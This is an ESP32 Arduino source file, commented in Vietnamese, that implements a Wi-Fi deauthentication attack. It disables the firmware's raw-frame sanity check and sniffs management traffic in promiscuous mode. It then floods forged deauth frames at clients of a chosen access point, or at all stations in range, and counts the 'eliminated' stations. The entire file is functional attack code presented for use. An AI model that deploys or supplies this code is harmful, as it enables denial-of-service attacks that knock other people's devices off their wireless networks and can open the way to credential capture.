#include <Arduino.h>
#include <esp_wifi.h>
#include "definitions.h"

// Cấu trúc gói tin Deauth (rút gọn)
typedef struct {
    uint8_t frame_control[2];
    uint8_t duration[2];
    uint8_t dest[6];
    uint8_t source[6];
    uint8_t bssid[6];
    uint16_t seq_ctrl;
    uint16_t reason;
} deauth_frame_t;

deauth_frame_t deauth_frame;
int deauth_type = DEAUTH_TYPE_SINGLE;
int eliminated_stations = 0;
wifi_promiscuous_filter_t filt = { .filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT };

// Ghi đè hàm kiểm tra để cho phép gửi gói tin thô
extern "C" int ieee80211_raw_frame_sanity_check(int32_t arg, int32_t arg2, int32_t arg3) {
    return 0;
}

// Khai báo hàm gửi gói tin thô của ESP-IDF
esp_err_t esp_wifi_80211_tx(wifi_interface_t ifx, const void *buffer, int len, bool en_sys_seq);

IRAM_ATTR void sniffer(void *buf, wifi_promiscuous_pkt_type_t type) {
    const wifi_promiscuous_pkt_t *raw_packet = (wifi_promiscuous_pkt_t *)buf;
    const wifi_packet_t *packet = (wifi_packet_t *)raw_packet->payload;
    const mac_hdr_t *mac_header = &packet->hdr;
    const uint16_t packet_length = raw_packet->rx_ctrl.sig_len - sizeof(mac_hdr_t);
    if (packet_length < 0) return;

    if (deauth_type == DEAUTH_TYPE_SINGLE) {
        if (memcmp(mac_header->dest, deauth_frame.source, 6) == 0) {
            memcpy(deauth_frame.dest, mac_header->src, 6);
            for (int i = 0; i < NUM_FRAMES_PER_DEAUTH; i++) {
                esp_wifi_80211_tx(WIFI_IF_AP, &deauth_frame, sizeof(deauth_frame), false);
            }
            eliminated_stations++;
        } else return;
    } else { // DEAUTH_TYPE_ALL
        if ((memcmp(mac_header->dest, mac_header->bssid, 6) == 0) && 
            (memcmp(mac_header->dest, "\xFF\xFF\xFF\xFF\xFF\xFF", 6) != 0)) {
            memcpy(deauth_frame.dest, mac_header->src, 6);
            memcpy(deauth_frame.bssid, mac_header->dest, 6);
            memcpy(deauth_frame.source, mac_header->dest, 6);
            for (int i = 0; i < NUM_FRAMES_PER_DEAUTH; i++) {
                esp_wifi_80211_tx(WIFI_IF_STA, &deauth_frame, sizeof(deauth_frame), false);
            }
        } else return;
    }
    BLINK_LED(DEAUTH_BLINK_TIMES, DEAUTH_BLINK_DURATION);
}

void start_deauth(int wifi_number, int attack_type, uint16_t reason) {
    eliminated_stations = 0;
    deauth_type = attack_type;
    deauth_frame.reason = reason;

    if (deauth_type == DEAUTH_TYPE_SINGLE) {
        WiFi.softAP(AP_SSID, AP_PASS, WiFi.channel(wifi_number));
        memcpy(deauth_frame.bssid, WiFi.BSSID(wifi_number), 6);
        memcpy(deauth_frame.source, WiFi.BSSID(wifi_number), 6);
    } else {
        WiFi.softAPdisconnect();
        WiFi.mode(WIFI_MODE_STA);
    }

    esp_wifi_set_promiscuous(true);
    esp_wifi_set_promiscuous_filter(&filt);
    esp_wifi_set_promiscuous_rx_cb(&sniffer);
}

void stop_deauth() {
    esp_wifi_set_promiscuous(false);
    eliminated_stations = 0;
    WiFi.mode(WIFI_AP);
}

void blink_led(int num_times, int blink_duration) {
#ifdef LED
    for (int i = 0; i < num_times; i++) {
        digitalWrite(LED, HIGH);
        delay(blink_duration);
        digitalWrite(LED, LOW);
        delay(blink_duration);
    }
#endif
}